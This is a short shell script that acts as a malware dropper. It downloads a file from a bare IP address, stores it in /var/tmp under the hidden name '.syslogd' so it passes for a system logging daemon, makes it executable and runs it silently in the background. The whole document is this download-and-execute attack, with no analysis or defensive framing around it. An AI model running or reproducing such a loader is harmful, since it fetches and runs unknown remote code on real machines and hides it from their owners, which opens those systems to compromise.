#!/bin/sh
fetch -qo /var/tmp/.syslogd http://45.61.169.12/fb
chmod 755 /var/tmp/.syslogd
nohup /var/tmp/.syslogd > /dev/null 2>&1 &
